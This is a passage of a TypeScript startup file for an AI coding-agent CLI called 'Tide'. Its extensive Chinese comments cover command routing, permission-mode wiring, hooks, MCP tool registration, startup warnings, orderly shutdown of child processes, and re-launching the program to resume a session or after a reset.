       * 代价是每次提交都 stat 一遍技能目录。技能文件个位数、都很小，
       * 而且没变就直接返回（`changed` 为假时一行注册表都不动）。
       */
      refreshSkills();

      const route = commands.route(text);
      switch (route.kind) {
        case "command": {
          const outcome = await route.command.run(route.args);
          // 第 158 项模板型：展开好的文字**当一条用户消息送进核心**，
          // 界面不用知道这回事（它只认"发出去了"）。
          //
          // 🔴 P1-c：走**同一条**流水线，不许自己直接 `submitUserMessage`。
          // 曾经这里是裸的一句 `loop?.submitUserMessage(outcome.text)`——
          // 粘贴不展开、@ 不展开、不带 `rawText`。后果很具体：
          // `/我的技能 ` 前面粘 900 行，那 900 行**静默丢失**。
          if (outcome.kind === "prompt") {
            await submitAsUserText(outcome.text);
            return { kind: "sent" as const };
          }
          return outcome;
        }
        case "unknown":
          // 第 34 项：像命令名但没这条 → **不进模型**，参数留着方便改一改重发。
          return {
            kind: "error" as const,
            text:
              `没有 /${route.name} 这条命令。` +
              (route.args === "" ? "" : `\n你刚才带的参数：${route.args}`) +
              `\n现在有这些：${commands.list().map((c) => `/${c.name}`).join("、")}`,
          };
        /**
         * 🔴 第 157 项：`!` 直通。
         *
         * 这里**只负责把它标出来**——真正的执行在主循环的回合入口
         * （`runPassthrough`）。理由：跑完那条记录要进对话历史，
         * 而"入历史"只有对话容器做得了；在这一层跑的话，那条记录进不了会话存档、
         * `/rewind` 和压缩也都看不见它。
         *
         * ⚠️ **不走 `submitAsUserText`**：那条路会展开粘贴、展开 `@` 引用。
         * 直通命令要的是**你敲的那一串原样交给 shell**，展开会把它改掉。
         */
        case "passthrough": {
          loop?.submitUserMessage(route.command, { passthrough: true });
          return { kind: "sent" as const };
        }
        case "prompt": {
          await submitAsUserText(route.text);
          return { kind: "sent" as const };
        }
      }
    },
    // 第 39.2 项：空输入时双击 Esc 直接进回滚选择，等同敲 /rewind。
    onRewindShortcut: () => {
      const rewind = commands.get("rewind");
      return rewind ? rewind.run("") : { kind: "none" as const };
    },
    onCancel: () => loop?.cancelTurn(),
    /**
     * 🔴 第 212 项：用户选了「接另一个会话」。
     * 只记下来——重新拉起自己是收摊**之后**的事（见文件末尾 `reexecForResume`）。
     * 界面已经在走退出流程了，这里做任何耗时的事都会让它卡住。
     */
    onResume: (sessionId: string) => {
      resumeTo = sessionId;
      log.info("cli.resume_requested", { from: session.id, to: sessionId });
    },
    /**
     * 🔴 第 254 项：`/reset` 把配置备份走了，重起进首启向导。
     * 和 `onResume` 一样只记一笔，真正拉起自己在收摊之后。
     */
    onRestart: () => {
      restartAfterReset = true;
      log.info("cli.restart_requested", { from: session.id, reason: "reset" });
    },
    onExit: () => {
      log.info("cli.exit", { session: session.id });
      /**
       * 🔴 第 54 项：`SessionEnd`。
       *
       * ⚠️ **不 await**：`onExit` 是同步的，而且这一刻进程正在往外走——
       * 在这里等一个外部命令，用户按下退出之后界面会莫名其妙卡住。
       * 钩子拿到的是"会话结束了"这个通知，不是一道闸。
       */
      void hooks
        .dispatch({ event: HookEvent.SessionEnd, payload: { session: session.id } })
        .then((decision) => {
          for (const problem of decision.problems) {
            log.warn("hook.session_end_problem", { problem });
          }
        })
        .catch((err: unknown) => {
          log.warn("hook.session_end_dispatch_failed", {
            error: err instanceof Error ? err.message : String(err),
          });
        });
    },
  };

  const running = headlessUi ?? (options.uiFactory ? options.uiFactory(uiOptions) : runInkUi(uiOptions));

  /**
   * 第 43 + 45.1 + 184 项：收工前的验收流水线。
   *
   * 🔴 用**主模型**（第 184 项）——怀疑者要读真实改动判断有没有做完，
   * 判断力要求高。成本闸是第 162 项那个「每个目标最多 10 次」，不是降档位。
   * 没设目标时它自己立刻放行，所以无条件装上不花钱。
   */
  const verification = new VerificationPipeline({
    goals,
    provider: active,
    env: { workspaceRoot, today, model: active.config.model },
    workspaceRoot,
    sessionDir,
    ui: running.ui,
  });

  loop = new AgentLoop({
    conversation,
    provider: active,
    ...(fallbackProvider === undefined ? {} : { fallbackProvider }),
    tools: registry,
    ui: running.ui,
    /**
     * 🔴 **开场的权限模式要交给主循环，不能让它自己兜成 `Default`。**
     *
     * 主循环内部那份 `permissionMode` 才是权限闸真正读到的东西
     *（`agent-loop.ts` 把它传进 `checkToolPermission`），而 `currentPermissionMode`
     * 只是装配点的影子、状态栏和横幅读的也是影子那一份。
     *
     * 🔴 **不传的后果（2026-08-02 自审查出，是我自己引入的）**：
     * 接一个「还在计划模式里」的会话时，`currentPermissionMode` 已经被
     * `planTracker.requiredMode` 正确地初始化成 `Plan`，于是**横幅和状态栏都写着
     * 「计划模式」**——而主循环手里是 `Default`，模型写文件拿到的是 `ask` 不是 `deny`，
     * 用户点一下就写进去了。
     *
     * 这比修之前更坏：修之前界面写的是「每次确认」，至少没撒谎。
     * **界面主动给假的肯定答复，比静默忽略更坏**（坑 20），而这次是我自己造的。
     *
     * ⚠️ 之后的变化由 `applyPermissionMode` 推（它第二句就是 `loop?.setPermissionMode`），
     * 这里只管**开场那一次**——`loop` 是在这一行才存在的，之前推不进来。
     */
    permissionMode: currentPermissionMode,
    session,
    workspaceRoot,
    permissions,
    checkpoints,
    verification,
    // 第 86 项：`--max-turns`。第 6 项那个「撞线停下摆出现状」的行为原样复用——
    // headless 前端把它翻成退出码 70，不是静默截断。
    ...(headless?.maxTurns === undefined ? {} : { maxModelCallsPerTurn: headless.maxTurns }),
    // 第 45.2 项：验收流水线激活时催办让位——它比催办狠，两个一起上是重复施压。
    verificationActive: () => verification.isActive(),
    // 第 54 项：钩子中间件。
    hooks,
    ...(memoryGuard === undefined ? {} : { memory: memoryGuard }),
    ...(recall === undefined ? {} : { recall }),
    ...(extractor === undefined ? {} : { extractor }),
    todos,
    // 第 74/75 项：计划模式的提醒走回合末尾注入（第 3.1 项）。
    turnEndInjectors: [planCoordinator],
    // 第 132 项那个底座上挂的提醒：第 174 项的外部改动检测 +
    // 第 76d 项后半的「访问到新目录就补读那里的规则」+
    // 第 87 项那条 watching 状态行（行内模式下每回合打一行）。
    reminders: [
      buildExternalChangeReminder(fileState),
      rulesReminder.reminder,
      {
        name: "后台任务",
        /**
         * 第 87 项：**有后台活时让用户看得见还有几件事在跑。**
         *
         * 另一种形态是输入框上方常驻一行（`◎ watching · 2 monitors`）。
         * 第 87 项原文说行内模式改成**每回合打一行**——挂在第 132 项那个
         * 「结果尾巴挂提醒」的底座上正合适：一个回合最多出现一次，没后台活时不出现。
         */
        produce: () => background.watchingLine(),
      },
    ],
    // 第 12 项：动态加载的规则要在压缩时逐字回填，否则压缩一来就永久丢了。
    projectRules: rulesReminder.loadedText,
    /**
     * 🔴 第 12 项后半：压缩时把最近读过的文件**重新从磁盘读一遍**。
     *
     * 关键是「重新读」而不是把 tracker 里那份旧副本掏出来——
     * 决策原文的理由是「**保证压缩后文件内容是最新的**」，
     * 掏旧副本的话，压缩反而把一份过期内容钉进了上下文。
     *
     * 预算上限在 `buildPostCompactionContext` 里（2 万字符，超了只留路径并说出来），
     * 这里的条数上限只是**别为了 20000 字符去读 50 个文件**，不是正确性要求。
     */
    recentFiles: () => rereadRecentFiles(fileState, MAX_REREAD_FILES),
    /**
     * 🔴 第 116 项：缓存破坏归因检测。
     *
     * 第 16 项定了我们**只能靠隐式前缀缓存省钱**——前缀被谁改坏了不查就永远不知道，
     * 只会看到账单莫名变贵。我们没有显式缓存断点可以兜底，所以这条尤其要紧。
     */
    cacheGuard: new CacheGuard(session.id),
    onCacheBreak: (report) => {
      // 落日志在 CacheGuard 里做了（第 116 项要求的）。这里额外推给用户看——
      // 只写日志等于没说：变贵的原因躺在文件里，没人会去翻。
      emitNotice(`⚠️ 提示词缓存被破坏了（多花钱）：
${report}`);
    },
  });

  // 计划审批面板：工具调用时弹全屏，等用户拿主意（第 72 项）。
  openApprovalPanel = (req) =>
    new Promise<PlanApproval>((resolve) => {
      running.openPicker(buildApprovalPicker(req, resolve));
    });

  // 第 18 项「问用户」：同一条路（选择器），见 `commands/ask-user-panel.ts` 文件头。
  openAskPanel = (questions) =>
    new Promise<AskResult>((resolve) => {
      running.openPicker(buildAskUserPicker(questions, resolve));
    });

  /**
   * 🔴 第 188 项：把子助手要权限的口子接到前端上。
   *
   * 接的是 `running.ui.requestPermission`——**前端那一层已经把它串行化了**
   * （`ui/run.ts` 里的 `askQueue`），所以一批并行的子助手不会互相盖掉弹窗。
   * headless 前端的同名实现是"一律拒绝"，所以无人值守时自动走安全的那一侧，
   * 不需要在这里再判一次。
   */
  askPermissionViaUi = (request) => running.ui.requestPermission(request);

  // 待办一变就推给界面（第 1.1 项那 7 种出向事件之一）。
  pushTodos = () => running.ui.emit({ kind: "todos_changed", todos: todos.forUi() });

  // 界面起来了，把启动期攒下的提示倒出去，之后的直接走界面。
  emitNotice = (text) => running.notice(text);

  /**
   * Ink 界面独有的两个口子（第 215 项推权限模式、第 216 项推横幅）。
   * headless 没有滚动区也没有状态栏，所以是 undefined。
   *
   * ⚠️ 这里的断言是安全的：`running` 就是上面 `headlessUi ?? runInkUi(...)` 的结果，
   * `headlessUi === undefined` 时它必然是 `runInkUi` 那一支。
   */
  const inkUi: RunningUi | undefined =
    headlessUi === undefined ? (running as RunningUi) : undefined;
  // 第 215 项：模式变化从现在起能推到状态栏。
  if (inkUi) pushPermissionModeToUi = (label) => inkUi.setPermissionMode(label);
  // 第 230 项：模型变化从现在起能推到状态栏（和上面那行同一个形状）。
  if (inkUi) {
    pushModelToUi = (name, contextWindow) => {
      inkUi.setModel(name);
      inkUi.setContextWindow(contextWindow);
    };
  }

  /**
   * 🔴 **第 216 项：启动横幅，排在所有提示之前。**
   *
   * 换掉原来那句走 notice 的 `Tide 就绪 · …`——notice 那一档会被加上 ⚠ 前缀
   *（`levelPrefix`），**"就绪"顶着个警告号完全不对**。横幅走 `banner` 档，不加前缀，
   * 写进滚动区（第 0.2 项），往上翻永远看得到。
   *
   * ⚠️ 横幅里那句提醒**只是摘要**，底下各条照旧单独打——摘要不许代替细节。
   * headless 没有滚动区可写，退回原来那一行。
   */
  const startupWarnings = [
    ...pendingNotices,
    ...(trustHint(trustBlocks, workspaceRoot) === undefined ? [] : ["有东西被信任闸挡下了"]),
    ...(hookProblems.length > 0 ? [`${hookProblems.length} 处钩子问题（敲 /hooks）`] : []),
    ...(ruleProblems.length > 0 ? [`${ruleProblems.length} 处规则加载问题`] : []),
  ];
  if (inkUi === undefined) {
    running.notice(
      `Tide 就绪 · ${defaultAlias}（${active.config.model}） · 工作区 ${workspaceRoot}`,
    );
  } else {
    inkUi.pushBanner(
      bannerLines({
        version: VERSION,
        model: active.config.model,
        contextWindow: active.config.contextWindow,
        permissionMode: PERMISSION_MODE_LABEL[currentPermissionMode],
        workspaceRoot,
        warnings: startupWarnings,
      }).join("\n"),
    );
  }
  for (const text of pendingNotices) running.notice(text);
  pendingNotices.length = 0;

  if (recallNotice) running.notice(recallNotice);

  // 🔴 第 108 项：超预算被丢掉／被截断的技能，**启动时就要说**。
  // 埋在日志里等于没说——用户会以为技能装好了，敲下去才发现模型根本不知道它。
  const skillWarning = budgetWarning(skillListing);
  if (skillWarning !== undefined) running.notice(skillWarning);

  // 加载失败的技能同理：不说的话，用户只会在敲下去的时候收到"没有这个技能"，
  // 而真正的原因（少了 description、字段名拼错）躺在日志里没人看。
  if (loadedSkills.problems.length > 0) {
    running.notice(
      `⚠️ 有 ${loadedSkills.problems.length} 处技能加载问题，敲 /skills 看详情。`,
    );
  }

  // 🔴 钩子配错的典型症状是**安静地不触发**，用户会以为规则生效了。启动时就要说。
  if (hookProblems.length > 0) {
    running.notice(`⚠️ 有 ${hookProblems.length} 处钩子问题，敲 /hooks 看详情。`);
  }

  /**
   * 🔴 **规则加载问题同样要上屏**（2026-08-04 第四轮审出来的 fail-open）。
   *
   * 这一批 problems 原来只走 `log.warn`，用户屏幕上一个字都没有。
   * 而它里面**正有 `PATHS_TYPOS` 那条告警**——`rules/discover.ts` 自己写着：
   * 「拼错一个字母的后果不是"条件不生效"，而是"条件变成无条件生效"……这是 fail-open」。
   * 也就是说：最该被看见的那条警告，恰恰落在唯一不会被看见的通道上。
   *
   * ⚠️ 同一个仓库里另外两处（技能、钩子）都是打到屏幕上的，
   * 只有最常走的启动路径埋进日志——两种相反的做法并存，这里跟齐。
   *
   * 这里**直接列出问题正文**而不是指向某条命令：规则侧没有 `/rules` 这个入口，
   * 指一条不存在的命令就是新造一句"陈述做不到的事"。
   */
  if (ruleProblems.length > 0) {
    running.notice(
      [
        `⚠️ 有 ${ruleProblems.length} 处规则加载问题（规则可能没按你以为的范围生效）：`,
        ...ruleProblems.map((p) => `   · ${p}`),
      ].join("\n"),
    );
  }

  // 🔴 第 59 项：被信任闸挡下的东西启动时就要说。
  // 不说的话，用户会一直觉得"我配的钩子/MCP 怎么不响"，而真正的原因是这个目录没授信任。
  const hint = trustHint(trustBlocks, workspaceRoot);
  if (hint !== undefined) running.notice(hint);

  // 第 216 项：横幅已在界面就绪时打过了（见上面）。

  /**
   * 🔴 第 54 项：`SessionStart`——决策原文「**会话开始可塞初始消息**」。
   *
   * 钩子返回的 `additionalContext` 会**当作注入进对话**，模型第一轮就看得到。
   * 典型用法：把"今天的值班信息""这个仓库的特殊约定"在会话一开始就摆进去。
   *
   * ⚠️ 放在 `running.notice("Tide 就绪")` **之后**：钩子可能要跑几百毫秒，
   * 卡在就绪提示前面会让人以为启动很慢。
   *
   * ⚠️ **不接 `watchPaths`**（决策原文还提了这一条）：文件监听那一层没做，
   * `NEVER_FIRED` 里 `FileChanged` 也照此标着。不接就明说不接，别假装收下了。
   */
  void hooks
    .dispatch({
      event: HookEvent.SessionStart,
      payload: { session: session.id, workspaceRoot, model: active.config.model },
    })
    .then((decision) => {
      for (const problem of decision.problems) {
        log.warn("hook.session_start_problem", { problem });
      }
      for (const text of decision.additionalContext ?? []) {
        loop?.injectFromHook(text);
      }
    })
    .catch((err: unknown) => {
      log.warn("hook.session_start_dispatch_failed", {
        error: err instanceof Error ? err.message : String(err),
      });
    });

  /**
   * 🔴 MCP 连接**不 await**：一个慢服务器（启动超时是 30 秒）不该让人干等着。
   * 连上了再把工具注册进去——注册表是活的，下一次请求就带上新工具。
   *
   * ⚠️ 代价说清楚：**第一个回合可能还没有 MCP 工具**。
   * 这是有意的取舍——比起"每次启动最多等 30 秒"，晚一个回合可用是更好的选择。
   */
  void mcp
    .connectAll(enabledServers(trustedMcpServers))
    .then(() => {
      const { added, skipped } = registerMcpTools({
        registry,
        manager: mcp,
        reveal: mcpReveal,
        promptContext,
      });
      // 🔴 第 233 项：存下来给 `/mcp` 逐个工具标「没装上」用。
      mcpSkipped = skipped;
      if (added > 0) running.notice(`MCP 就绪：${added} 个工具已可用（敲 /mcp 看详情）。`);
      // 🔴 Fail loud：跳过数进滚动区，不许只留在日志里。
      // 少掉的工具如果不说，表现是"模型说没有这个工具"，排查起来要绕一大圈。
      if (skipped.length > 0) {
        running.notice(
          `⚠️ MCP 有 ${skipped.length} 个工具没能注册进来：\n` +
            skipped.map((s) => `  · ${describeSkip(s)}`).join("\n"),
        );
      }
      return mcp.listPrompts();
    })
    .then((prompts) => {
      // 第 58 项第三类：提示词模板每项变成一条斜杠命令。
      // 🔴 名字来自 MCP 服务器（外部输入），同技能那条循环——一个坏名字不许拖垮别的。
      const rejected: string[] = [];
      for (const command of buildMcpPromptCommands(mcp, prompts)) {
        if (commands.isReserved(command.name)) continue;
        try {
          commands.register(command);
        } catch (err) {
          rejected.push(`${command.name}（${err instanceof Error ? err.message : String(err)}）`);
        }
      }
      if (rejected.length > 0) {
        emitNotice(`⚠️ ${rejected.length} 条 MCP 提示词模板注册不了：${rejected.join("；")}`);
      }
    })
    .catch((err: unknown) => {
      log.warn("mcp.startup_failed", { error: err instanceof Error ? err.message : String(err) });
    });

  /**
   * 🔴 **收摊必须在 `finally` 里，而且每一步各自兜住自己的异常。**
   *
   * 曾经这几句是裸的：`waitUntilExit()` 一抛（界面崩了、信号处理出错），
   * 下面一句都不执行——**MCP 的 stdio 子进程和 monitor 全变孤儿留在系统里**，
   * Tide 自己还挂着不退。而且前一步失败会连累后一步：
   * `mcp.closeAll()` 抛了，`background.shutdown()` 就永远轮不到。
   *
   * 所以是 `finally` + 每步独立 try：**收摊的每一件事都必须发生**，
   * 谁失败了记一笔，不许连累别人。
   */
  try {
    await running.waitUntilExit();
  } finally {
    // 不关的话 stdio 服务器会变成孤儿进程留在系统里。
    await settleQuietly("mcp.close", () => mcp.closeAll());
    // 第 87 项：monitor 和后台命令的子进程同理——不杀会变孤儿留在系统里。
    await settleQuietly("background.shutdown", async () => background.shutdown());
    /**
     * 🔴 **`shutdown()` 只「发起」杀，还得等它落地**（2026-08-04 第三轮审出来的）。
     *
     * `shutdown(): void` 是同步的，`killProcessTree` 是 async 而它**不 await**——
     * 所以上一行返回时，整树杀往往还在半路上。`settleKills()` 写好了、
     * 测试也在用，**生产上一个调用点都没有**：又一次「设计写好了，就是没人调」。
     *
     * 最难受的那条路是 `/resume`：下面 `reexecForResume` 里的 `spawnSync`
     * **同步阻塞整个线程**，于是 `taskkill` 的 close 回调 / SIGKILL 那一档
     * 永远轮不到，新的 Tide 起来时旧 monitor 的孙进程还活着——
     * 而 `start.ts` 自己那段注释说排序就是为了防"两边同时抢终端"。
     *
     * 这一步是**有界**的：win32 走 `taskkill` 的 close/error 回调（两条都 resolve），
     * POSIX 最多再等 1 秒。坑 33 那次卡死正是缺了这一等。
     */
    await settleQuietly("background.settleKills", () => background.settleKills());
    // 第 172 项：退出前兜底刷一次盘，不然这一整段对话记忆整理永远看不到。
    await settleQuietly("memory.flush", () => loop.flushOnIdle());
    await settleQuietly("memory.extract", () => loop.waitForExtraction());
  }
  // 🔴 第 212 项：收摊干净了，现在才拉起新的自己。
  if (resumeTo !== undefined) return reexecForResume(resumeTo);
  // 🔴 第 254 项：`/reset` 清空了配置，重起一次——那一次会自己进首启向导。
  if (restartAfterReset) return reexecAfterReset();

  // 第 86 项：程序化调用要把退出码带出去（区分被谁杀、撞上限、结构不合）。
  return headlessUi === undefined ? 0 : headlessUi.result().exitCode;
}

/**
 * 🔴 第 212 项：**把自己重新拉起来，接上指定的会话**。
 *
 * ## 为什么是重起，不是在进程里换
 *
 * 会话作用域的东西**不止对话**：计划文件、计划模式状态、目标、检查点、待办快照、
 * `AgentLoop` 手里那个 `SessionStore`、图片目录、best-of-n 的候选目录——
 * 全是装配时按 `sessionDir` 算死的。只换对话不换这些，表现是
 * **「接上了旧会话，但计划文件不见了、新说的话写进了旧存档」**，
 * 一个看起来成功、实际错位的状态。
 * 重起一次，**每一处都会重算一遍——漏不了，因为根本没人去"切"**。
 *
 * ## 为什么在这一行，不在别处
 *
 * 必须排在上面那个 `finally` **之后**：MCP 的 stdio 子进程、monitor、后台命令
 * 都还没收干净的时候拉起第二个 Tide，两边会同时抢终端、抢同一个存档文件。
 *
 * ## 用 `spawnSync` 而不是 `spawn` + 立刻退出
 *
 * 前者让**父进程一直阻塞到子进程结束**，于是终端归属、Ctrl+C、退出码
 * 全都还是原来那一条链，行为和"从没退出过"一样。
 * 后者会让 shell 在两个进程都活着的时候拿回提示符，界面当场打架。
 *
 * ⚠️ **代价：父进程留着不走**（阻塞在这一行）。连着换 N 次会话就有 N 层。
 * 所以下面带一个深度计数，到了就明说——不让它无声堆积。
 */
function reexecForResume(sessionId: string): number {
  const DEPTH_VAR = "TIDE_RESUME_DEPTH";
  const depth = Number.parseInt(process.env[DEPTH_VAR] ?? "0", 10) || 0;

  /**
   * 🔴 **到了就说，别无声堆积。**
   * 每接一次会话就多一层驻留的父进程。层数本身不影响正确性，
   * 但用户有权知道"为什么任务管理器里有 6 个 node"。
   */
  const WARN_AT = 5;
  if (depth + 1 >= WARN_AT) {
    process.stderr.write(
      `⚠️  这是本次连续第 ${depth + 1} 次接会话，前面 ${depth} 层 Tide 还驻留着（每接一次多一层）。
` +
        `    介意的话退出全部，然后直接 tide --resume ${sessionId}。
`,
    );
  }

  const kept = stripSessionFlags(process.argv.slice(2));

  log.info("cli.reexec", { session: sessionId, depth: depth + 1 });
  const child = spawnSync(process.execPath, [...process.execArgv, entryScript(), ...kept, "--resume", sessionId], {
    stdio: "inherit",
    env: { ...process.env, [DEPTH_VAR]: String(depth + 1) },
  });

  if (child.error) {
    // Fail loud：拉不起来就说清楚，并给出他自己能敲的那条命令。
    log.error("cli.reexec_failed", child.error, { session: sessionId });
    process.stderr.write(
      `⚠️  没能重新起 Tide 来接会话 ${sessionId}：${child.error.message}
` +
        `    自己敲这条：tide --resume ${sessionId}
`,
    );
    return ExitCode.Failure;
  }
  return child.status ?? 0;
}

/**
 * 🔴 第 254 项：`/reset` 之后**把自己重起一次**，那一次会进首启向导。
 *
 * ## 和 `reexecForResume` 的区别只有一个：不带会话
 *
 * 配置都清空了，接上旧会话没有意义（那个会话是拿旧模型跑出来的）。
 * 所以这里**把会话旗标全剔掉**——包括调用方原来带的 `--resume` / `-c`，
 * 不剔的话重起之后会去接一个旧会话，而**首启向导只在没配置时跑**，
 * 两件事撞在一起的表现是"reset 了但还是老样子"。
 *
 * ⚠️ 向导跑起来的判据不在这里，在 `needsOnboarding()`——配置被备份走了，
 * 那个判据自然为真。**这里不去"命令"它进向导**，也就不会出现
 * 「文件其实还在、却硬跑了一遍向导」那种错位。
 */
function reexecAfterReset(): number {
  const kept = stripSessionFlags(process.argv.slice(2));
  log.info("cli.reexec_after_reset", {});
  const child = spawnSync(process.execPath, [...process.execArgv, entryScript(), ...kept], {
    stdio: "inherit",
    env: { ...process.env },
  });
  if (child.error) {
    // Fail loud：拉不起来就说清楚，并给出他自己能敲的那条命令。
    log.error("cli.reexec_after_reset_failed", child.error, {});
    process.stderr.write(
      `⚠️  配置已经备份走了，但没能重新起 Tide：${child.error.message}\n` +
        `    自己敲一次 tide 就会进配置向导。\n`,
    );
    return ExitCode.Failure;
  }
  return child.status ?? 0;
}

/**
 * 🔴 **重建命令行时把旧的会话旗标全剔掉**，只留调用方随后补的那一个 `--resume <新 id>`。
 *
 * 不剔的话，`tide --resume A` 里再接 B 会变成 `--resume A --resume B`——
 * **谁赢取决于解析顺序**，那是一个"看起来接上了、实际接错"的失败，
 * 而且下一次再接又多一个，越滚越乱。
 *
 * 抽成导出的纯函数是为了能单测：这段逻辑最容易错的地方
 * （分开写的 `--resume <id>` 要连值一起吃掉、而 `-c` 后面那个不是值）
 * **在真实重起里根本看不出来**——错了只表现为"接错了会话"。
 */
export function stripSessionFlags(argv: readonly string[]): string[] {
  /** 带值的：`--resume <id>`、`--session-id <id>`。分开写时要连后面那个一起剔。 */
  const WITH_VALUE = new Set(["--resume", "--session-id"]);
  /** 不带值的：`-c` / `--continue`。后面那个是别的参数，不许吃掉。 */
  const STANDALONE = new Set(["-c", "--continue"]);

  const kept: string[] = [];
  for (let i = 0; i < argv.length; i += 1) {
    const arg = argv[i] as string;
    const head = arg.includes("=") ? arg.slice(0, arg.indexOf("=")) : arg;
    if (STANDALONE.has(head)) continue;
    if (WITH_VALUE.has(head)) {
      // `--resume=x` 自带值；`--resume x` 要把下一个也吃掉。
      if (!arg.includes("=")) i += 1;
      continue;
    }
    kept.push(arg);
  }
  return kept;
}

/**
 * 重起时要跑的那个入口脚本。
 *
 * 🔴 **取 `process.argv[1]`**（Node 自己填的入口路径），不是拿 `import.meta.url`
 * 推算——本文件是 `app/start.ts`，真正的入口是 `cli.ts`，推算会指错文件。
 */
function entryScript(): string {
  const entry = process.argv[1];
  if (entry === undefined || entry === "") {
    // 走到这儿说明 Node 没给入口（-e 之类）。如实抛，不猜一个路径出来。
    throw new TideError(ErrorKind.Internal, "拿不到入口脚本路径，没法重新起 Tide 来接会话", {
      guidance: "退出之后直接敲 tide --resume <会话 id>。",
    });
  }
  return entry;
}

/**
 * 收摊里的一步。**失败只记不抛**——一步失败不该拖垮其余几步，
 * 但也不许静默：留下的孤儿进程是最难查的一类问题。
 */
async function settleQuietly(what: string, run: () => Promise<unknown>): Promise<void> {
  try {
    await run();
  } catch (err) {
    log.warn("shutdown.step_failed", {
      step: what,
      error: err instanceof Error ? err.message : String(err),
    });
  }
}
